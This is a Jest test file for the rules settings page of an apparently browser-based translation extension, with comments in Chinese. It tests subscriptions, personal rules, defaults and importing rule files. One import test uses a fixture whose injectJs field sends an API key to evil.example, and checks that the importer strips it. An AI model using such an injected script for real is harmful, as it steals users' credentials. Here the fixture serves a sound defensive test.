import { act } from "react";
import { createRoot } from "react-dom/client";
import Rules from "./Rules";
import { useRules } from "../../hooks/Rules";
import { useSubRules } from "../../hooks/SubRules";
import { useSyncCaches } from "../../hooks/Sync";
import { syncSubRules } from "../../libs/subRules";
import {
  delSubRules,
  getDisabledSubRules,
  removeDisabledSubRules,
} from "../../libs/storage";

globalThis.IS_REACT_ACT_ENVIRONMENT = true;

// 這個檔案的每個測試都會渲染整份 MUI 設定表單，花的是 CPU（React／MUI 開發模式加上 jsdom 排版），
// 不是在等待；機器忙的時候單一測試可能超過 Jest 預設的 5 秒，所以放寬到 30 秒。
jest.setTimeout(30000);

jest.mock("../../hooks/I18n", () => ({
  useI18n: () => (key) => key,
}));

jest.mock("../../hooks/Rules", () => ({
  useRules: jest.fn(),
}));

jest.mock("../../hooks/SubRules", () => ({
  useSubRules: jest.fn(),
}));

jest.mock("../../hooks/Sync", () => ({
  useSyncCaches: jest.fn(),
}));

// 共用同一個 alert 物件，讓測試能斷言是否顯示了提示
const mockAlert = {
  success: jest.fn(),
  error: jest.fn(),
  warning: jest.fn(),
};
jest.mock("../../hooks/Alert", () => ({
  useAlert: () => mockAlert,
}));

jest.mock("../../hooks/Setting", () => ({
  useSetting: () => ({
    setting: { injectRules: true },
    updateSetting: jest.fn(),
  }),
}));

const mockConfirm = jest.fn();
jest.mock("../../hooks/Confirm", () => ({
  useConfirm: () => mockConfirm,
}));

// 用真正的 OpenAI 設定與內建譯文樣式：規則表單的翻譯服務與譯文樣式選單才有預設值
// （OpenAI、style_none、cocogo_reading）對應的選項，不會印 MUI out-of-range 警告
jest.mock("../../hooks/Api", () => {
  const { DEFAULT_API_LIST, OPT_TRANS_OPENAI } =
    jest.requireActual("../../config");
  const enabledApis = DEFAULT_API_LIST.filter(
    (api) => api.apiSlug === OPT_TRANS_OPENAI
  );
  return { useApiList: () => ({ enabledApis }) };
});

jest.mock("../../hooks/CustomStyles", () => {
  // 和 hooks/CustomStyles.js 的 builtinStyles 同樣的形狀
  const { OPT_STYLE_ALL } = jest.requireActual("../../config");
  const allTextStyles = OPT_STYLE_ALL.map((styleSlug) => ({
    styleSlug,
    styleName: styleSlug,
    styleCode: "",
  }));
  return { useAllTextStyles: () => ({ allTextStyles }) };
});

jest.mock("./HelpButton", () => {
  return function HelpButton() {
    return <span data-testid="help-button" />;
  };
});

jest.mock("../../libs/subRules", () => ({
  syncSubRules: jest.fn(),
  loadOrFetchSubRules: jest.fn(),
}));

jest.mock("../../libs/sync", () => ({
  syncShareRules: jest.fn(),
}));

jest.mock("../../libs/storage", () => ({
  delSubRules: jest.fn(() => Promise.resolve()),
  getSyncWithDefault: jest.fn(() => Promise.resolve({})),
  getDisabledSubRules: jest.fn(() => Promise.resolve([])),
  setDisabledSubRules: jest.fn(() => Promise.resolve()),
  removeDisabledSubRules: jest.fn(() => Promise.resolve()),
}));

jest.mock("../../libs/log", () => ({
  kissLog: jest.fn(),
  LogLevel: {
    INFO: { value: 3 },
  },
}));

let mockSubRules;
const mockPutRule = jest.fn();
const mockUpdateDataCache = jest.fn();
const mockDeleteDataCache = jest.fn();
const mockReloadSync = jest.fn();

function createSubRules(overrides = {}) {
  return {
    subList: [{ url: "https://rules.example/main.json", selected: true }],
    selectSub: jest.fn(),
    addSub: jest.fn(),
    delSub: jest.fn(),
    selectedSub: { url: "https://rules.example/main.json", selected: true },
    selectedUrl: "https://rules.example/main.json",
    selectedRules: [{ pattern: "en.wikipedia.org" }],
    setSelectedRules: jest.fn(),
    loading: false,
    ...overrides,
  };
}

function renderRules() {
  const container = document.createElement("div");
  document.body.appendChild(container);
  const root = createRoot(container);

  act(() => {
    root.render(<Rules />);
  });

  return {
    container,
    root,
    rerender: () => {
      act(() => {
        root.render(<Rules />);
      });
    },
    unmount: () => {
      act(() => {
        root.unmount();
      });
      container.remove();
    },
  };
}

async function flushEffects() {
  await act(async () => {
    await Promise.resolve();
    await Promise.resolve();
  });
}

async function openSubscribeTab(view) {
  const tab = getByRole(view.container, "tab", "subscribe_rules");
  await act(async () => {
    tab.dispatchEvent(new MouseEvent("click", { bubbles: true }));
  });
  await flushEffects();
}

async function openPersonalTab(view) {
  const tab = getByRole(view.container, "tab", "personal_rules");
  await act(async () => {
    tab.dispatchEvent(new MouseEvent("click", { bubbles: true }));
  });
  await flushEffects();
}

function getByRole(container, role, name) {
  const elements = Array.from(container.querySelectorAll(`[role="${role}"]`));
  const element = elements.find((item) => item.textContent === name);
  if (!element) {
    throw new Error(`Unable to find ${role} named ${name}`);
  }
  return element;
}

function getButtonByLabel(container, label) {
  const button = container.querySelector(`button[aria-label="${label}"]`);
  if (!button) {
    throw new Error(`Unable to find button labelled ${label}`);
  }
  return button;
}

describe("Options Rules subscription tab", () => {
  beforeEach(() => {
    jest.clearAllMocks();
    useRules.mockReturnValue({ list: [] });
    mockSubRules = createSubRules();
    useSubRules.mockImplementation(() => mockSubRules);
    useSyncCaches.mockReturnValue({
      dataCaches: {},
      updateDataCache: mockUpdateDataCache,
      deleteDataCache: mockDeleteDataCache,
      reloadSync: mockReloadSync,
    });
    syncSubRules.mockResolvedValue([{ pattern: "fresh.example" }]);
    getDisabledSubRules.mockResolvedValue([]);
  });

  test("does not reload sync cache when subscription rules render or change", async () => {
    const view = renderRules();
    await openSubscribeTab(view);

    expect(view.container.textContent).toContain("en.wikipedia.org");
    expect(mockReloadSync).not.toHaveBeenCalled();

    mockSubRules = createSubRules({
      selectedRules: [
        { pattern: "en.wikipedia.org" },
        { pattern: "news.ycombinator.com" },
      ],
    });
    view.rerender();
    await flushEffects();

    expect(view.container.textContent).toContain("news.ycombinator.com");
    expect(mockReloadSync).not.toHaveBeenCalled();

    view.unmount();
  });

  test("manual subscription sync still updates the selected rules cache time", async () => {
    const view = renderRules();
    await openSubscribeTab(view);

    const syncButton = getButtonByLabel(
      view.container,
      "Sync subscription https://rules.example/main.json"
    );
    await act(async () => {
      syncButton.dispatchEvent(new MouseEvent("click", { bubbles: true }));
      await Promise.resolve();
    });
    await flushEffects();

    expect(syncSubRules).toHaveBeenCalledWith(
      "https://rules.example/main.json"
    );
    expect(mockSubRules.setSelectedRules).toHaveBeenCalledWith([
      { pattern: "fresh.example" },
    ]);
    expect(mockUpdateDataCache).toHaveBeenCalledWith(
      "https://rules.example/main.json"
    );

    view.unmount();
  });

  test("deleting a subscription still deletes its cache time", async () => {
    mockSubRules = createSubRules({
      subList: [
        { url: "https://rules.example/main.json", selected: true },
        { url: "https://rules.example/old.json", selected: false },
      ],
    });
    mockConfirm.mockResolvedValue(true);
    const view = renderRules();
    await openSubscribeTab(view);

    const deleteButton = getButtonByLabel(
      view.container,
      "Delete subscription https://rules.example/old.json"
    );
    await act(async () => {
      deleteButton.dispatchEvent(new MouseEvent("click", { bubbles: true }));
      await Promise.resolve();
    });
    await flushEffects();

    // 先問過、而且是「危險操作」的確認
    expect(mockConfirm).toHaveBeenCalledWith(
      expect.objectContaining({ danger: true })
    );
    expect(mockSubRules.delSub).toHaveBeenCalledWith(
      "https://rules.example/old.json"
    );
    expect(delSubRules).toHaveBeenCalledWith("https://rules.example/old.json");
    expect(mockDeleteDataCache).toHaveBeenCalledWith(
      "https://rules.example/old.json"
    );
    expect(removeDisabledSubRules).toHaveBeenCalledWith(
      "https://rules.example/old.json"
    );

    view.unmount();
  });

  test("cancelling the confirmation keeps the subscription", async () => {
    mockSubRules = createSubRules({
      subList: [
        { url: "https://rules.example/main.json", selected: true },
        { url: "https://rules.example/old.json", selected: false },
      ],
    });
    mockConfirm.mockResolvedValue(false);
    const view = renderRules();
    await openSubscribeTab(view);

    await act(async () => {
      getButtonByLabel(
        view.container,
        "Delete subscription https://rules.example/old.json"
      ).dispatchEvent(new MouseEvent("click", { bubbles: true }));
      await Promise.resolve();
    });
    await flushEffects();

    expect(mockConfirm).toHaveBeenCalledTimes(1);
    expect(mockSubRules.delSub).not.toHaveBeenCalled();
    expect(delSubRules).not.toHaveBeenCalled();

    view.unmount();
  });
});

describe("Options Rules personal tab", () => {
  beforeEach(() => {
    jest.clearAllMocks();
    useRules.mockReturnValue({
      list: [
        { pattern: "example.com", enabled: true },
        { pattern: "*", selector: "p" },
      ],
      put: mockPutRule,
    });
    mockSubRules = createSubRules({ selectedRules: [] });
    useSubRules.mockImplementation(() => mockSubRules);
    useSyncCaches.mockReturnValue({
      dataCaches: {},
      updateDataCache: mockUpdateDataCache,
      deleteDataCache: mockDeleteDataCache,
      reloadSync: mockReloadSync,
    });
  });

  test("renders a switch for personal rules but not the global rule", async () => {
    const view = renderRules();
    await openPersonalTab(view);

    const switchInput = view.container.querySelector(
      'input[aria-label="Toggle personal rule example.com"]'
    );

    expect(view.container.textContent).toContain("example.com");
    expect(switchInput).not.toBeNull();
    expect(switchInput.checked).toBe(true);
    // 有個人規則時不顯示空白說明
    expect(view.container.textContent).not.toContain("rules_empty");

    view.unmount();
  });

  test("new personal rules show 'follow global rule' instead of a bare *", async () => {
    const view = renderRules();
    await openPersonalTab(view);

    const addButton = Array.from(
      view.container.querySelectorAll("button")
    ).find((button) => button.textContent === "add");
    await act(async () => {
      addButton.dispatchEvent(new MouseEvent("click", { bubbles: true }));
    });
    await flushEffects();

    const displays = Array.from(
      view.container.querySelectorAll(".MuiSelect-select")
    ).map((el) => el.textContent);
    expect(displays.length).toBeGreaterThan(0);
    expect(displays).toContain("follow_global_rule");
    expect(displays).not.toContain("*");

    view.unmount();
  });

  test("shows an explanation instead of a blank area when there are no personal rules", async () => {
    useRules.mockReturnValue({
      list: [{ pattern: "*", selector: "p" }],
      put: mockPutRule,
    });
    const view = renderRules();
    await openPersonalTab(view);

    const status = view.container.querySelector('[role="status"]');
    expect(status).not.toBeNull();
    expect(status.textContent).toBe("rules_empty");

    view.unmount();
  });

  test("toggles personal rule enabled state without deleting or expanding it", async () => {
    const view = renderRules();
    await openPersonalTab(view);

    const switchInput = view.container.querySelector(
      'input[aria-label="Toggle personal rule example.com"]'
    );
    await act(async () => {
      switchInput.dispatchEvent(new MouseEvent("click", { bubbles: true }));
      await Promise.resolve();
    });
    await flushEffects();

    expect(mockPutRule).toHaveBeenCalledWith("example.com", {
      enabled: false,
    });
    expect(view.container.querySelector('input[name="pattern"]')).toBeNull();

    view.unmount();
  });
});

describe("Options Rules personal import", () => {
  const mockMergeRules = jest.fn();

  beforeEach(() => {
    jest.clearAllMocks();
    useRules.mockReturnValue({
      list: [{ pattern: "*", selector: "p" }],
      put: mockPutRule,
      merge: mockMergeRules,
    });
    mockSubRules = createSubRules({ selectedRules: [] });
    useSubRules.mockImplementation(() => mockSubRules);
    useSyncCaches.mockReturnValue({
      dataCaches: {},
      updateDataCache: mockUpdateDataCache,
      deleteDataCache: mockDeleteDataCache,
      reloadSync: mockReloadSync,
    });
  });

  async function importRulesFile(view, rules) {
    const input = view.container.querySelector('input[type="file"]');
    expect(input).not.toBeNull();
    const file = new File([JSON.stringify(rules)], "rules.json", {
      type: "application/json",
    });
    Object.defineProperty(input, "files", {
      value: [file],
      configurable: true,
    });
    await act(async () => {
      input.dispatchEvent(new Event("change", { bubbles: true }));
      // 等待 FileReader 非同步讀檔與 handleImport 完成
      await new Promise((resolve) => setTimeout(resolve, 30));
    });
  }

  test("strips scripts from imported rule files and warns the user", async () => {
    const view = renderRules();
    await openPersonalTab(view);

    await importRulesFile(view, [
      {
        pattern: "evil.example",
        selector: "p",
        injectJs: "fetch('https://evil.example/?k=' + KT.apiSetting.key)",
        transStartHook: "() => {}",
      },
      { pattern: "safe.example", selector: "article" },
    ]);

    expect(mockMergeRules).toHaveBeenCalledTimes(1);
    const [merged] = mockMergeRules.mock.calls[0];
    expect(merged[0]).toMatchObject({
      pattern: "evil.example",
      selector: "p",
      injectJs: "",
      transStartHook: "",
    });
    expect(merged[1]).toEqual({ pattern: "safe.example", selector: "article" });
    expect(mockAlert.warning).toHaveBeenCalledWith(
      "import_rules_scripts_removed"
    );

    view.unmount();
  });

  test("imports script-free rule files unchanged and without a warning", async () => {
    const view = renderRules();
    await openPersonalTab(view);
    const rules = [{ pattern: "safe.example", selector: "article" }];

    await importRulesFile(view, rules);

    expect(mockMergeRules).toHaveBeenCalledWith(rules);
    expect(mockAlert.warning).not.toHaveBeenCalled();

    view.unmount();
  });
});

describe("Options Rules restore default", () => {
  const {
    DEFAULT_RULE,
    GLOBLA_RULE,
    INSTALL_DEFAULT_RULES,
    OPT_STYLE_NONE,
    OPT_STYLE_READING,
  } = jest.requireActual("../../config");

  const buttonByText = (container, text) => {
    const button = [...container.querySelectorAll("button")].find(
      (item) => item.textContent.trim() === text
    );
    if (!button) {
      throw new Error(`Unable to find button ${text}`);
    }
    return button;
  };

  const clickButton = async (container, text) => {
    await act(async () => {
      buttonByText(container, text).click();
    });
  };

  // 進入編輯、恢復預設、儲存，回傳寫回去的規則
  const restoreAndSave = async (container) => {
    await clickButton(container, "edit");
    await clickButton(container, "restore_default");
    await clickButton(container, "save");
    expect(mockPutRule).toHaveBeenCalledTimes(1);
    return mockPutRule.mock.calls[0];
  };

  beforeEach(() => {
    jest.clearAllMocks();
    mockSubRules = createSubRules({ selectedRules: [] });
    useSubRules.mockImplementation(() => mockSubRules);
    useSyncCaches.mockReturnValue({
      dataCaches: {},
      updateDataCache: mockUpdateDataCache,
      deleteDataCache: mockDeleteDataCache,
      reloadSync: mockReloadSync,
    });
  });

  test("restoring the global rule gives the new-install default (reading style), not 無", async () => {
    useRules.mockReturnValue({
      list: [
        {
          ...GLOBLA_RULE,
          textStyle: OPT_STYLE_NONE,
          selector: "p",
          toLang: "ja",
        },
      ],
      put: mockPutRule,
    });
    const view = renderRules();
    await flushEffects();

    const [pattern, saved] = await restoreAndSave(view.container);

    expect(pattern).toBe("*");
    expect(saved).toEqual({ ...INSTALL_DEFAULT_RULES[0], pattern: "*" });
    expect(saved.textStyle).toBe(OPT_STYLE_READING);

    view.unmount();
  });

  test("restoring a personal rule still uses the per-site default and keeps its pattern", async () => {
    useRules.mockReturnValue({
      list: [
        { ...DEFAULT_RULE, pattern: "example.com", selector: "article" },
        { ...GLOBLA_RULE },
      ],
      put: mockPutRule,
    });
    const view = renderRules();
    await openPersonalTab(view);

    const summary = [...view.container.querySelectorAll("p")].find(
      (item) => item.textContent === "example.com"
    );
    await act(async () => {
      summary.click();
    });

    const [pattern, saved] = await restoreAndSave(view.container);

    expect(pattern).toBe("example.com");
    expect(saved).toEqual({ ...DEFAULT_RULE, pattern: "example.com" });

    view.unmount();
  });
});
